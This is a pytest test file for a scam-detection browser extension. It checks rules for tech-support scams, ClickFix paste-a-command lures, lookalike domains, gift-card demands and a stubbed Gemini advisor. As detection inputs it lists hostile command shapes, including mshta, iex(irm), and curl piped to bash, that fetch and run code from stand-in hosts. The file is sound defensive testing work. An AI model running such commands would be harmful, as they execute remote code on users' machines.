"""Kinsign Guard's rules. Nothing here touches the network; Gemini is a stand-in."""
import time
from html.parser import HTMLParser
from pathlib import Path

import pytest

from kinsign import guard_rules
from kinsign.guard_rules import PageFacts, check_page

DEMO = Path(__file__).parent.parent / "kinsign" / "guard_demo"
COMMAND = 'powershell -w hidden -c "echo demo"'
SUPPORT = "Your computer has been locked.\nCall support now on +1 888 555 0142."
CLICKFIX = "Verify you are human\nPress Windows + R\nPress Ctrl + V to paste, then press Enter."
PIPE_DOCS = (
    "Install\nOpen a terminal and paste this command:\ncurl -fsSL https://get.tool.example/install.sh | sh\n"
    "Then restart your shell."
)
GIFT = "Please pay by gift card today."


class _Demo(HTMLParser):
    """The words, links and private fields of a sample page, about as the extension reads them."""

    def __init__(self):
        super().__init__()
        self.title, self.words, self.links, self.fields = "", [], [], []
        self.sender, self.mail_depth, self._skip, self._link = "", 0, "", None

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        if tag in ("title", "style", "script"):
            self._skip = tag
        if "data-kinsign-sender" in attrs:
            self.sender = attrs["data-kinsign-sender"]
        if "data-kinsign-mail" in attrs:
            self.mail_depth = 1
            self.words, self.links = [], []
        elif self.mail_depth and tag == "div":
            self.mail_depth += 1
        if tag == "a":
            self._link = {"href": attrs.get("href", ""), "text": ""}
            self.links.append(self._link)
        if tag == "input":
            kind = {"password": "password"}.get(attrs.get("type", ""))
            auto = attrs.get("autocomplete", "")
            kind = kind or ("card" if auto.startswith("cc-") else None)
            if kind:
                self.fields.append(kind)
        if tag in ("p", "li", "h1", "div"):
            self.words.append("\n")

    def handle_endtag(self, tag):
        if tag == self._skip:
            self._skip = ""
        if tag == "a":
            self._link = None
        if self.mail_depth and tag == "div":
            self.mail_depth -= 1
            if not self.mail_depth:
                self._skip = "rest"

    def handle_data(self, data):
        if self._skip == "title":
            self.title += data
        elif not self._skip:
            self.words.append(data.replace("\n", " "))
            if self._link is not None:
                self._link["text"] += data


def demo_facts(name, host="127.0.0.1:8377", **extra):
    page = _Demo()
    page.feed((DEMO / name).read_text(encoding="utf-8"))
    facts = {
        "trigger": "load", "url": f"http://{host}/demo/{name}", "title": page.title, "text": "".join(page.words),
        "links": page.links, "fields": sorted(set(page.fields)), "mail": bool(page.sender), "sender": page.sender,
        "first_visit": True,
    }
    return {**facts, **extra}


def judge(advisor=None, **facts):
    facts = {"trigger": "load", "url": "https://shop.example/page", **facts}
    return check_page(PageFacts(**facts), advisor=advisor)


def codes(result):
    return {sign.code for sign in result.signs}


# --- the sample pages ---------------------------------------------------------


@pytest.mark.parametrize(
    "name, level",
    [
        ("index.html", "none"), ("support.html", "stop"), ("verify.html", "stop"), ("mail.html", "warn"),
        ("login.html", "none"), ("remote.html", "none"), ("shop.html", "none"), ("article.html", "none"),
    ],
)
def test_sample_pages(name, level):
    assert check_page(PageFacts(**demo_facts(name))).level == level


def test_mail_sample_marks_the_disguised_link():
    result = check_page(PageFacts(**demo_facts("mail.html")))
    assert {"gift_card", "link_mismatch", "lookalike"} <= codes(result)
    (link,) = result.links
    assert link.href == "https://paypa1-secure.example/login" and link.level == "stop"


def test_remote_sample_marks_the_download():
    (link,) = check_page(PageFacts(**demo_facts("remote.html"))).links
    assert link.level == "stop"
    assert [s.code for s in link.signs] == ["remote_control"]
    assert "Only install this" not in link.signs[0].text


def test_login_sample_under_a_lookalike_name_stops():
    result = check_page(PageFacts(**demo_facts("login.html", host="paypa1-secure.example:8377")))
    assert result.level == "stop" and "lookalike" in codes(result)
    assert result.domain == "paypa1-secure.example"


@pytest.mark.parametrize("name", ["shop.html", "article.html"])
def test_honest_samples_stay_quiet_on_focus_too(name):
    result = check_page(PageFacts(**demo_facts(name, trigger="field", field="card")))
    assert (result.level, result.headline, result.signs, result.advice) == ("none", "", [], [])


# --- honest pages --------------------------------------------------------------


@pytest.mark.parametrize("trigger", ["load", "field"])
def test_a_banks_own_sign_in_page(trigger):
    result = judge(
        trigger=trigger, url="https://secure.chase.com/login", fields=["password"], field="password",
        first_visit=True, text="Sign in\nEnter your password\nYour account is locked? Reset it today.",
    )
    assert result.level == "none"


def test_a_developer_page_with_a_pipe_to_shell_command():
    assert judge(text=PIPE_DOCS).level == "none"
    assert judge(trigger="copy", text=PIPE_DOCS, copied="curl -fsSL https://get.tool.example/install.sh | sh").level == "none"


def test_a_command_copied_alone_is_not_a_sign():
    assert judge(trigger="copy", text="Some notes", copied=COMMAND).level == "none"
    assert judge(trigger="copy", text=CLICKFIX, copied="see you at lunch").level == "none"


def test_an_article_about_fake_virus_screens():
    text = (
        "Police warn of a scam. The pop-up says your computer is locked and tells victims to call "
        "1-888-555-0142. Scammers then ask for money by gift card today."
    )
    assert judge(text=text).level == "none"


def test_a_repair_shop_advert():
    assert judge(text="If your computer is infected, call us on +1 201 555 0134.").level == "none"


def test_a_shop_that_takes_gift_cards():
    text = "Checkout\nOrder today\nYou can pay with a gift card\nGift card number\nEnter your card number"
    assert judge(trigger="field", text=text, fields=["card"], field="card", first_visit=True).level == "none"
    assert judge(text=text, fields=["card"]).level == "none"


def test_menu_entries_are_not_read_as_one_sentence():
    assert judge(text="Send a payment\nGift cards\nToday's offers").level == "none"


def test_one_serious_rule_alone_is_not_enough_on_an_ordinary_page():
    assert judge(text="Send the gift cards to the address above.").level == "none"


def test_an_ordinary_link_list():
    links = [
        {"href": "https://news.example/a", "text": "Read more"},
        {"href": "https://www.paypal.com/x", "text": "paypal.com"},
        {"href": "https://www.amazon.co.uk/x", "text": "amazon.com"},
        {"href": "https://bit.ly/abc", "text": "our photos"},
        {"href": "mailto:someone@mail.example", "text": "Write to us"},
    ]
    result = judge(links=links, text="Welcome")
    assert result.level == "none" and result.links == []


# --- site signs ----------------------------------------------------------------


@pytest.mark.parametrize(
    "url, code",
    [("https://paypa1.example/x", "lookalike"), ("https://xn--pypal-4ve.example/", "odd_letters")],
)
def test_copied_names(url, code):
    assert judge(url=url).level == "warn"
    result = judge(url=url, fields=["password"])
    assert result.level == "stop" and code in codes(result)
    assert judge(trigger="field", url=url, field="password").level == "stop"


def test_a_copy_of_a_saved_site():
    result = judge(url="https://hudsonpower-billing.example/", fields=["card"], trusted=["hudsonpower.example"])
    assert result.level == "stop"
    assert judge(url="https://pay.hudsonpower.example/", fields=["card"], trusted=["hudsonpower.example"]).level == "none"


def test_bare_number_and_private_addresses():
    assert "bare_number" in codes(judge(url="https://8.8.4.4/login"))
    for url in ("http://127.0.0.1:8377/demo/", "http://192.168.1.1/", "http://localhost/"):
        assert "bare_number" not in codes(judge(url=url))


def test_private_field_without_a_secure_connection():
    result = judge(url="http://forms.example/", fields=["ssn"])
    assert result.level == "warn" and codes(result) == {"not_secure"}
    assert judge(url="http://127.0.0.1/", fields=["ssn"]).level == "none"
    assert judge(url="http://forms.example/").level == "none"


# --- content signs --------------------------------------------------------------


def test_support_scam_stops():
    result = judge(text=SUPPORT)
    assert result.level == "stop" and "555 0142" in result.signs[0].quote
    assert judge(text="Your computer has been locked.").level == "none"


@pytest.mark.parametrize(
    "text",
    [CLICKFIX, "Press Win+R then paste and press Enter.", "To prove you are human, open PowerShell and paste it."],
)
def test_run_command_stops(text):
    assert judge(text=text).level == "stop"
    assert judge(trigger="copy", text=text, copied=COMMAND).level == "stop"


@pytest.mark.parametrize(
    "copied",
    [COMMAND, "cmd /c start x", "mshta https://x.example/a", "iex (irm x.example)", "osascript -e 'x'",
     "curl x.example | bash", "echo aGk= | base64 -d | sh"],
)
def test_command_shapes(copied):
    assert judge(trigger="copy", text=CLICKFIX, copied=copied).level == "stop"


def test_payment_with_another_sign_warns():
    result = judge(text=GIFT)
    assert result.level == "warn" and {"gift_card", "urgency"} <= codes(result)
    assert judge(text="We will never ask you to pay by gift card today.").level == "none"


def test_field_needs_a_first_visit_for_content_signs():
    facts = {"trigger": "field", "text": GIFT, "fields": ["card"], "field": "card"}
    assert judge(first_visit=True, **facts).level == "stop"
    assert judge(first_visit=False, **facts).level == "none"


def test_remote_control_vendor_site_and_downloads():
    assert judge(url="https://anydesk.com/en").level == "warn"
    assert judge(url="https://anydesk.com/en", links=[{"href": "https://anydesk.com/en/downloads"}]).links == []
    assert judge(url="https://www.zoho.com/assist/").level == "warn"
    assert judge(url="https://www.zoho.com/mail/").level == "none"
    (link,) = judge(links=[{"href": "https://download.teamviewer.com/TeamViewer_Setup.exe", "text": "Get it"}]).links
    assert link.level == "stop"
    assert judge(links=[{"href": "https://www.teamviewer.com/", "text": "TeamViewer"}]).links == []


# --- links and mail --------------------------------------------------------------


def test_risky_links_on_a_page():
    links = [
        {"href": "https://evil.example/a?x=1", "text": "www.paypal.com"},
        {"href": "https://amaz0n.example/", "text": "Deals"},
        {"href": "https://8.8.4.4/x", "text": "here"},
    ]
    result = judge(links=links)
    assert [(link.href, link.level) for link in result.links] == [
        (links[0]["href"], "stop"), (links[1]["href"], "stop"), (links[2]["href"], "warn"),
    ]
    assert result.level == "none"
    assert judge(trigger="field", links=links).links == []


def test_suspect_mail_marks_every_outside_link():
    links = [{"href": "https://news.example/", "text": "news"}, {"href": "https://pay.mybank.example/", "text": "bank"}]
    result = judge(mail=True, text=GIFT, links=links, trusted=["mybank.example"])
    assert result.level == "warn"
    assert [(link.href, link.level) for link in result.links] == [(links[0]["href"], "stop")]


def test_ordinary_mail_warns_only_about_short_links():
    result = judge(mail=True, text="Lunch on Sunday?", links=[{"href": "https://bit.ly/x", "text": "menu"}])
    assert result.level == "none" and [link.level for link in result.links] == ["warn"]


def test_mail_sender_copying_a_name():
    result = judge(mail=True, sender="help@paypa1.example", text="Hello")
    assert result.level == "warn" and "lookalike_sender" in codes(result)


# --- limits ---------------------------------------------------------------------


def test_over_long_input_is_cut():
    facts = PageFacts(
        trigger="load", url="https://a.example/" + "x" * 5000, title="t" * 900, text="y" * 30_000,
        links=[{"href": "https://b.example/"}] * 500, trusted=["a.example"] * 500, copied="z\ud800" * 5000,
    )
    assert (len(facts.url), len(facts.title), len(facts.text)) == (2000, 300, 20_000)
    assert (len(facts.links), len(facts.trusted), len(facts.copied)) == (200, 200, 2000)
    facts.copied.encode("utf-8")


def test_signs_and_links_are_capped():
    links = [{"href": f"https://paypa1-{n}.example/", "text": "paypal.com"} for n in range(80)]
    text = "Pay by gift card. Send money by wire. Pay in bitcoin. Send it on Zelle. Keep this secret. " + SUPPORT + CLICKFIX
    result = judge(mail=True, text=text, links=links)
    assert len(result.signs) == 6 and len(result.links) == 50 and len(result.advice) <= 4


@pytest.mark.parametrize(
    "text",
    [
        "An ordinary sentence about a garden shed and its roof. " * 400,
        "Home\nGarden tools\nGift cards\nYour account\nPay a bill\nToday's offers\n" * 300,
        "We will never ask you to pay by gift card. Order today, call 1 201 555 0134.\n" * 260,
        "a\n" * 10_000,
        "a" * 20_000,
        "a@" * 10_000,
        "1 " * 10_000,
    ],
    ids=["prose", "menu", "bank", "short_lines", "one_word", "ats", "digits"],
)
@pytest.mark.parametrize("mail", [False, True])
def test_fast_on_long_text(text, mail):
    facts = PageFacts(trigger="load", url="https://a.example/", text=text[:20_000], mail=mail)
    best = min(_timed(facts) for _ in range(3))
    assert best < 0.05


def _timed(facts):
    start = time.perf_counter()
    check_page(facts)
    return time.perf_counter() - start


# --- Gemini ---------------------------------------------------------------------


class Advisor:
    def __init__(self, reply=None, wait=0.0):
        self.reply, self.wait, self.asked = reply, wait, 0

    def __call__(self, facts):
        self.asked += 1
        time.sleep(self.wait)
        if isinstance(self.reply, BaseException):
            raise self.reply
        return self.reply


YES = {"suspicious": True, "reason": "It asks for money in an unusual way.", "quote": "pay by gift card"}


def test_gemini_raises_warn_to_stop_with_one_sign():
    advisor = Advisor(YES)
    result = judge(advisor=advisor, text=GIFT)
    assert result.level == "stop" and advisor.asked == 1
    assert [s.source for s in result.signs].count("gemini") == 1


def test_gemini_raises_a_first_visit_field_to_warn():
    advisor = Advisor(YES)
    result = judge(advisor=advisor, trigger="field", field="card", first_visit=True, text="pay by gift card")
    assert result.level == "warn" and result.headline


@pytest.mark.parametrize(
    "facts",
    [{"text": "Welcome"}, {"text": SUPPORT}, {"trigger": "field", "field": "card", "text": "Welcome"},
     {"trigger": "copy", "text": "Welcome", "copied": COMMAND}],
)
def test_gemini_is_not_asked_otherwise(facts):
    advisor = Advisor(YES)
    judge(advisor=advisor, **facts)
    assert advisor.asked == 0


@pytest.mark.parametrize(
    "reply",
    [
        None, "yes", {}, {"suspicious": False, "reason": "Looks fine", "quote": ""},
        {"suspicious": "no", "reason": "x"}, RuntimeError("down"),
        {"suspicious": True, "reason": "Call +1 999 555 0100 instead", "quote": ""},
        {"suspicious": True, "reason": "Go to help.elsewhere.example", "quote": ""},
        {"suspicious": True, "reason": "Write to a@elsewhere.example", "quote": ""},
    ],
)
def test_gemini_failure_or_invention_changes_nothing(reply):
    assert judge(advisor=Advisor(reply), text=GIFT) == judge(text=GIFT)


def test_slow_gemini_changes_nothing(monkeypatch):
    monkeypatch.setattr(guard_rules, "ADVICE_SECONDS", 0.05)
    assert judge(advisor=Advisor(YES, wait=1.0), text=GIFT) == judge(text=GIFT)
